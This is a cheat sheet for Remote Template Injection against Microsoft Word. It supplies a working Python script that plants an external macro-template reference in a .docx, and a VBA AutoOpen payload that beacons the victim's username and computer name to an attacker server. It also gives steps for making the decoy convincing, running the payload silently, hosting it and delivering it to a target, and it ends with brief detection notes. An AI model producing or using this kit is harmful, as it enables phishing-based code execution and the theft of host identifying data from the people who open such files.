# Remote Template Injection (RTI) — Cheat Sheet

## Overview
Remote Template Injection embeds a reference to an externally hosted `.dotm` template
inside a `.docx`. When the document is opened, Word fetches the remote template. If the
`.dotm` carries VBA, `AutoOpen` executes — bypassing the classic "malicious macro in the
delivered file" detection since the delivered `.docx` itself contains no macro code.

**Flow:** victim opens `.docx` → Word downloads `tpl.dotm` from attacker URL → VBA
`AutoOpen` executes → HTTP beacon callbacks with `USERNAME_COMPUTERNAME`.

---

## 1. Inject the Remote Template into a .docx (Python)

```python
#!/usr/bin/env python3
import os, re, sys, tempfile, zipfile, shutil
W_NS  = "http://schemas.openxmlformats.org/wordprocessingml/2006/main"
R_NS  = "http://schemas.openxmlformats.org/officeDocument/2006/relationships"
PR_NS = "http://schemas.openxmlformats.org/package/2006/relationships"
T_ATTACHED = R_NS + "/attachedTemplate"
T_SETTINGS = R_NS + "/settings"
CT_SETTINGS = "application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"
def read(p, default=None):
    if os.path.exists(p):
        with open(p, "r", encoding="utf-8") as f:
            return f.read()
    return default
def write(p, s):
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "w", encoding="utf-8", newline="") as f:
        f.write(s)
def patch_settings(s, rid):
    if "xmlns:r=" not in s:
        s = s.replace("<w:settings", f'<w:settings xmlns:r="{R_NS}"', 1)
    tag = f'<w:attachedTemplate r:id="{rid}"/>'
    if re.search(r"<w:attachedTemplate\b", s):
        s = re.sub(r"<w:attachedTemplate\b[^>]*?/>", tag, s, count=1)
    else:
        self_closing = re.search(r"<w:settings\b[^>]*?/>", s)
        if self_closing:
            s = s.replace(self_closing.group(0),
                          self_closing.group(0)[:-2] + ">" + tag + "</w:settings>", 1)
        else:
            m = re.search(r"<w:settings\b[^>]*?>", s)
            if not m:
                sys.exit("[-] settings.xml format not recognized")
            s = s[:m.end()] + tag + s[m.end():]
    if "<w:attachedTemplate" not in s:
        sys.exit("[-] attachedTemplate could not be inserted")
    return s
def main():
    if len(sys.argv) != 4:
        print("Usage: script.py <source.docx> <destination.docx> <template_url>")
        sys.exit(1)
    src, dst, url = sys.argv[1:4]
    tmp = tempfile.mkdtemp(prefix="rti_")
    with zipfile.ZipFile(src) as z:
        z.extractall(tmp)
    pr = os.path.join(tmp, "word", "_rels", "settings.xml.rels")
    rels = read(pr) or ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\r\n'
                        f'<Relationships xmlns="{PR_NS}"></Relationships>')
    rels = re.sub(r"<Relationship\b[^>]*attachedTemplate[^>]*/>", "", rels)
    used = set(re.findall(r'Id="(rId\d+)"', rels))
    rid  = next(f"rId{i}" for i in range(1, 500) if f"rId{i}" not in used)
    new = (f'<Relationship Id="{rid}" Type="{T_ATTACHED}" '
           f'Target="{url}" TargetMode="External"/>')
    rels = rels.replace("</Relationships>", new + "</Relationships>", 1)
    write(pr, rels)
    ps = os.path.join(tmp, "word", "settings.xml")
    s  = read(ps) or ('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\r\n'
                      f'<w:settings xmlns:w="{W_NS}" xmlns:r="{R_NS}"></w:settings>')
    write(ps, patch_settings(s, rid))
    pdr = os.path.join(tmp, "word", "_rels", "document.xml.rels")
    dr  = read(pdr)
    if dr and T_SETTINGS not in dr:
        used = set(re.findall(r'Id="(rId\d+)"', dr))
        srid = next(f"rId{i}" for i in range(1, 500) if f"rId{i}" not in used)
        dr = dr.replace("</Relationships>",
                        f'<Relationship Id="{srid}" Type="{T_SETTINGS}" '
                        'Target="settings.xml"/></Relationships>', 1)
        write(pdr, dr)
    pct = os.path.join(tmp, "[Content_Types].xml")
    ct  = read(pct)
    if ct and "/word/settings.xml" not in ct:
        ct = ct.replace("</Types>",
                        f'<Override PartName="/word/settings.xml" '
                        f'ContentType="{CT_SETTINGS}"/></Types>', 1)
        write(pct, ct)
    if os.path.exists(dst):
        os.remove(dst)
    with zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as z:
        for root, _, files in os.walk(tmp):
            for f in sorted(files):
                full = os.path.join(root, f)
                z.write(full, os.path.relpath(full, tmp).replace(os.sep, "/"))
    shutil.rmtree(tmp)
    print(f"[+] {dst} is ready  (rId={rid})\n[+] Target: {url}")
if __name__ == "__main__":
    main()
```

### Usage
```bash
python3 rti_inject.py base.docx malicious.docx http://ATTACKER_IP/tpl.dotm
```

**What it modifies inside the .docx:**
| Part | Change |
|---|---|
| `word/_rels/settings.xml.rels` | Adds `attachedTemplate` relationship → external `.dotm` URL |
| `word/settings.xml` | Inserts `<w:attachedTemplate r:id="..."/>` |
| `word/_rels/document.xml.rels` | Ensures a settings.xml relationship exists |
| `[Content_Types].xml` | Ensures settings.xml content-type override exists |

---

## 2. VBA Payload — Save as `tpl.dotm` (AutoOpen beacon, English, no comments)

```vba
Option Explicit
Private Const BEACON_URL_BASE As String = "http://10.0.135.101/beacon?"
Private Const TIMEOUT_RESOLVE As Long = 10000
Private Const TIMEOUT_CONNECT As Long = 10000
Private Const TIMEOUT_SEND As Long = 15000
Private Const TIMEOUT_RECEIVE As Long = 15000
Public Sub AutoOpen()
    Dim result As String
    result = SendBeacon()
    If result = "OK" Then
        MsgBox "RTI executed successfully. Office version: " & Application.Version, vbInformation, "Remote Template"
    Else
        MsgBox "RTI beacon FAILED." & vbCrLf & vbCrLf & result, vbExclamation, "Remote Template"
    End If
End Sub
Private Function SendBeacon() As String
    Dim h As Object
    Dim sURL As String
    Dim sID As String
    On Error GoTo ErrHandler
    sID = Environ$("USERNAME") & "_" & Environ$("COMPUTERNAME")
    If Len(sID) < 2 Then
        SendBeacon = "Reason: Could not resolve USERNAME/COMPUTERNAME environment variables."
        Exit Function
    End If
    sURL = BEACON_URL_BASE & sID
    Set h = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    If h Is Nothing Then
        SendBeacon = "Reason: Failed to create MSXML2.ServerXMLHTTP.6.0 object (ProgID not registered)."
        Exit Function
    End If
    h.setTimeouts TIMEOUT_RESOLVE, TIMEOUT_CONNECT, TIMEOUT_SEND, TIMEOUT_RECEIVE
    h.Open "GET", sURL, False
    h.setRequestHeader "User-Agent", "RTI-CheckIn/1.0"
    h.setRequestHeader "Cache-Control", "no-cache"
    h.Send
    Select Case h.Status
        Case 200 To 299
            SendBeacon = "OK"
        Case Else
            SendBeacon = "Reason: Server responded with HTTP status " & h.Status & " (" & h.statusText & ")." & vbCrLf & "URL: " & sURL
    End Select
CleanUp:
    Set h = Nothing
    Exit Function
ErrHandler:
    Dim sDetail As String
    sDetail = "Reason: VBA/HTTP runtime error." & vbCrLf & "Error Number : " & Err.Number & vbCrLf & "Description  : " & Err.Description & vbCrLf & "Source       : " & Err.Source & vbCrLf
    On Error Resume Next
    If Not h Is Nothing Then
        sDetail = sDetail & "HTTP Detail  : " & h.responseText & vbCrLf
    End If
    On Error GoTo 0
    sDetail = sDetail & "URL attempted: " & sURL
    SendBeacon = sDetail
    Resume CleanUp
End Function
```

### Building the .dotm
1. Open Word → new blank document → `Alt+F11` → paste VBA → save as **Word Macro-Enabled Template (.dotm)** named `tpl.dotm`.
2. Verify `AutoOpen` is in a standard module (not Document module is fine; both fire on template load).
3. Host `tpl.dotm` at the URL injected above.

### Key VBA error codes (shown in failure dialog)
| Err.Number | Meaning |
|---|---|
| `-2147012889` | DNS resolution failed (host not found) |
| `-2147012867` | Connection refused / host unreachable |
| `-2147012744` | Operation timed out |
| `-2146697210` | SSL/certificate error (HTTPS) |

**Silent mode:** to run silently on success and only alert on failure, move the success
`MsgBox` out / guard the failure `MsgBox` only. For fully silent operation, replace both
`MsgBox` calls with `Debug.Print` or remove them.

---

## 3. Base .docx

Create a clean, normal document with no macros — this is the only file the victim receives:

```bash
# Option A: Word (GUI) — create blank document, save as base.docx
# Option B: python-docx
python3 - <<'EOF'
from docx import Document
d = Document()
d.add_heading('Quarterly Report', 0)
d.add_paragraph('Please review the attached quarterly summary.')
d.save('base.docx')
EOF
```

Optionally make it look convincing (realistic filename, content, `Mark-of-the-Web`
present via download/delivery). The delivered file contains **zero macros** — only the
external template reference.

---

## 4. Hosting & Full Workflow

### Attacker HTTP server (Kali)
```bash
# Serves both /tpl.dotm and receives /beacon?USER_HOST callbacks
sudo python3 -m http.server 80 --bind 0.0.0.0

# Alternative port for beacon callbacks (run the injector with a different URL/port if needed)
python3 -m http.server 8080 --bind 0.0.0.0
```

Place `tpl.dotm` in the serving directory.

### End-to-end steps
```bash
# 1. Build clean base document
# (see section 3)

# 2. Inject remote template reference
python3 rti_inject.py base.docx malicious.docx http://ATTACKER_IP/tpl.dotm

# 3. Start HTTP server in the same dir as tpl.dotm
sudo python3 -m http.server 80 --bind 0.0.0.0

# 4. Deliver malicious.docx to the target (email / share / web download)

# 5. Watch the server log for check-ins:
#    10.x.x.x - - [date] "GET /tpl.dotm HTTP/1.1" 200 -
#    10.x.x.x - - [date] "GET /beacon?jdoe_WIN10-WS HTTP/1.1" 200 -
```

### Expected artifacts on the wire
| Request | Meaning |
|---|---|
| `GET /tpl.dotm` | Word fetched the remote template — RTI works |
| `GET /beacon?<user>_<host>` | VBA `AutoOpen` executed — code execution confirmed |

---

## 5. Detection & Forensics (blue-team notes)

- Sysmon Event ID 22 (DNS query) / EID 3 (network connection) from `WINWORD.EXE`
- `winword.exe` spawning outbound HTTP to unusual IPs
- `%APPDATA%\Microsoft\Templates` and Office cache: fetched templates land in
  `%APPDATA%\Microsoft\Word\Startup`-adjacent temp dirs / INetCache
- Inspect `.docx`: `word/_rels/settings.xml.rels` containing `TargetMode="External"`
  + `attachedTemplate` = strong RTI indicator
- YARA-ish rule idea: grep `attachedTemplate` with external `Target` inside docx XML parts
- Defense: disable "Allow network connections" for templates via GPO
  (`Trust Center > Trusted Locations / linked document policies`), block Office outbound,
  AMSDI/AMSI catches VBA at execution.
